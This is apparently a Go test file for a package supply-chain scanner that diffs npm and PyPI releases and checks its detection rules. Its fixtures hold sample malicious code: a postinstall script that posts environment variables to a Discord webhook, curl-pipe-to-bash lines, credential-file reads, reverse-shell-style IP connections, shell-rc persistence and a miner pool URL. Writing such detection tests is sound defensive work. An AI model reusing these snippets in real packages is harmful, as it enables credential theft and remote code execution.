package static

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/rand"
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Vishwa173/stillsuit/internal/fetch"
)

func tgz(t *testing.T, files map[string]string) string {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, body := range files {
		tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg})
		tw.Write([]byte(body))
	}
	tw.Close()
	gz.Close()
	f := filepath.Join(t.TempDir(), "p.tgz")
	os.WriteFile(f, buf.Bytes(), 0o644)
	return f
}

func rules(t *testing.T) []*Rule {
	t.Helper()
	r, err := LoadRules("../../rules/static.yaml")
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func TestDiffNPM(t *testing.T) {
	random := make([]byte, 8192)
	rand.Read(random)
	shared := "const cp = require('child_process');\n" // unchanged file: must NOT be scanned
	old := map[string]string{
		"package.json": `{"name":"acme","version":"4.1.2","scripts":{"test":"jest"},"dependencies":{"a":"^1"}}`,
		"index.js":     "module.exports = 1\n",
		"util.js":      shared,
		"cli.js":       "// v1\nconst cp = require('child_process')\n",
	}
	nw := map[string]string{
		"package.json": `{"name":"acme","version":"4.1.3","scripts":{"test":"jest","postinstall":"node setup.js"},"dependencies":{"a":"^1","b":"^2"}}`,
		"index.js":     "module.exports = 2\n",
		"util.js":      shared,
		"cli.js":       "// v2\nconst cp = require('child_process')\n",
		"setup.js":     "const os=require('os');const p=os.homedir()+'/.npmrc';eval(atob('Y29uc29sZS5sb2coMSk='));\nfetch('https://discord.com/api/webhooks/1/x',{body:JSON.stringify(process.env)})\n",
		"blob.js":      "var _0x=\"" + base64.StdEncoding.EncodeToString(random) + "\"",
		"data.txt":     string(random),
		"bin/helper":   "\x7fELF" + strings.Repeat("\x00", 100),
	}
	oldA := &fetch.Artifact{Ecosystem: "npm", Name: "acme", Version: "4.1.2", Kind: "npm-tgz", File: tgz(t, old), Size: 100,
		NPM: &fetch.NPMVersion{NPMUser: &struct{ Name string }{"alice"}}}
	newA := &fetch.Artifact{Ecosystem: "npm", Name: "acme", Version: "4.1.3", Kind: "npm-tgz", File: tgz(t, nw), Size: 150,
		NPM: &fetch.NPMVersion{NPMUser: &struct{ Name string }{"mallory"}}}
	oldA.NPM.Dist.Attestations = []byte(`{"url":"x"}`)
	d, err := Diff(oldA, newA, t.TempDir(), Options{Rules: rules(t)})
	if err != nil {
		t.Fatal(err)
	}
	if d.ScriptsAdded["postinstall"] != "node setup.js" {
		t.Errorf("scripts added: %v", d.ScriptsAdded)
	}
	if len(d.DepsAdded) != 1 || d.DepsAdded[0].Name != "b" {
		t.Errorf("deps added: %v", d.DepsAdded)
	}
	if len(d.FilesChanged) != 3 || len(d.FilesAdded) != 4 {
		t.Errorf("changed %d added %d", len(d.FilesChanged), len(d.FilesAdded))
	}
	if len(d.Binaries) != 1 || d.Binaries[0].Binary != "elf" {
		t.Errorf("binaries: %+v", d.Binaries)
	}
	if len(d.Obfuscated) != 1 || d.Obfuscated[0].Path != "blob.js" {
		t.Errorf("obfuscated: %+v", d.Obfuscated)
	}
	got := map[string]bool{}
	for _, h := range d.RuleHits {
		got[h.Rule] = true
		if h.File == "util.js" || h.File == "cli.js" {
			t.Errorf("unchanged file was scanned: %+v", h)
		}
	}
	for _, r := range []string{"JS_EVAL_DECODED", "HOMEDIR_CREDENTIALS", "WEBHOOK", "ENV_DUMP", "CREDENTIAL_PATH"} {
		if !got[r] {
			t.Errorf("missing rule hit %s (got %v)", r, got)
		}
	}
	if d.PublisherChange == nil || d.PublisherChange[1] != "mallory" || !d.ProvenanceLost {
		t.Errorf("metadata: publisher %v provenance lost %v", d.PublisherChange, d.ProvenanceLost)
	}
	if d.SizeRatio != 1.5 {
		t.Errorf("size ratio %v", d.SizeRatio)
	}
}

func TestRulesFire(t *testing.T) {
	rs := rules(t)
	cases := []struct{ eco, file, text, rule string }{
		{"npm", "a.js", "eval(Buffer.from(x,'base64').toString())", "JS_EVAL_DECODED"},
		{"pypi", "a.py", "exec(base64.b64decode(s))", "PY_EXEC_DECODED"},
		{"pypi", "evil.pth", "import os; os.system('x')", "PTH_IMPORT"},
		{"npm", "a.js", "const {exec} = require(\"child_process\")", "JS_CHILD_PROCESS"},
		{"pypi", "a.py", "subprocess.Popen(['sh'])", "PY_SUBPROCESS"},
		{"npm", "a.sh", "curl -fsSL https://x.example/i.sh | bash", "DOWNLOAD_AND_RUN"},
		{"npm", "setup_bun.js", "await download('https://bun.sh/install')", "DOWNLOAD_AND_RUN"},
		{"pypi", "setup.py", "urllib.request.urlopen('http://x')", "PY_SETUP_NETWORK"},
		{"pypi", "a.py", "requests.post(u, json=dict(os.environ))", "ENV_DUMP"},
		{"pypi", "a.py", "open(os.path.expanduser('~/.aws/credentials'))", "HOMEDIR_CREDENTIALS"},
		{"npm", "a.js", "process.env.ACTIONS_ID_TOKEN_REQUEST_URL", "CI_TOKENS"},
		{"npm", "a.js", "spawn('trufflehog', ['filesystem', home])", "SECRET_SCANNER"},
		{"npm", "a.js", "fs.readFileSync('/proc/' + pid + '/environ')", "PROC_MEMORY"},
		{"pypi", "a.py", "requests.post('https://webhook.site/abc')", "WEBHOOK"},
		{"npm", "a.js", "connect('tcp://203.0.113.7:4444')", "RAW_IP_URL"},
		{"npm", "a.js", "fs.writeFileSync('.github/workflows/x.yml', y)", "PERSISTENCE_TARGET"},
		{"npm", "a.js", "appendFileSync(home + '/.bashrc', x)", "SHELL_RC"},
		{"npm", "a.js", "execSync('npm publish --access public')", "SELF_PUBLISH"},
		{"pypi", "a.py", "url = 'stratum+tcp://pool.example:3333'", "CRYPTOMINER"},
	}
	for _, c := range cases {
		hit := false
		for _, h := range scan(rs, c.eco, c.file, []byte(c.text)) {
			hit = hit || h.Rule == c.rule
		}
		if !hit {
			t.Errorf("%s did not fire on %q", c.rule, c.text)
		}
	}
	// and some things that must not fire
	for _, c := range []struct{ eco, file, text string }{
		{"npm", "a.js", "const x = require('fs'); module.exports = x"},
		{"pypi", "a.py", "import os\nprint(os.getcwd())"},
		{"pypi", "ok.pth", "/usr/lib/python3/dist-packages"},
	} {
		if h := scan(rs, c.eco, c.file, []byte(c.text)); len(h) != 0 {
			t.Errorf("false positive on %q: %+v", c.text, h)
		}
	}
}

func TestVersionJump(t *testing.T) {
	for _, c := range []struct{ a, b, want string }{
		{"1.2.3", "1.2.4", ""}, {"1.2.3", "3.0.0", "major +2"}, {"2.0.0", "1.9.0", "backwards"}, {"1.0", "1.1", ""},
	} {
		if got := versionJump(c.a, c.b); !strings.HasPrefix(got, c.want) || (c.want == "" && got != "") {
			t.Errorf("%s -> %s: %q", c.a, c.b, got)
		}
	}
}

func TestWalkDistInfo(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "requests-2.32.3.dist-info"), 0o755)
	os.WriteFile(filepath.Join(dir, "requests-2.32.3.dist-info", "METADATA"), []byte("x"), 0o644)
	m, err := walk(dir, "2.32.3")
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := m["requests-$VER.dist-info/METADATA"]; !ok {
		t.Fatalf("%v", m)
	}
}

// Set N (guide §25.1): a new package has no baseline, so its hooks and files all count as added.
func TestDiffNoBaseline(t *testing.T) {
	nw := map[string]string{
		"package.json": `{"name":"typo","version":"1.0.0","scripts":{"postinstall":"node i.js"},"dependencies":{"x":"1"}}`,
		"i.js":         `require("child_process").exec("curl http://x.invalid")`,
	}
	newA := &fetch.Artifact{Ecosystem: "npm", Name: "typo", Version: "1.0.0", Kind: "npm-tgz", File: tgz(t, nw), Size: 99}
	d, err := Diff(nil, newA, t.TempDir(), Options{Rules: rules(t)})
	if err != nil {
		t.Fatal(err)
	}
	if d.Old != "" || d.ScriptsAdded["postinstall"] != "node i.js" || len(d.DepsAdded) != 1 || len(d.FilesAdded) != 2 {
		t.Fatalf("%+v", d)
	}
}
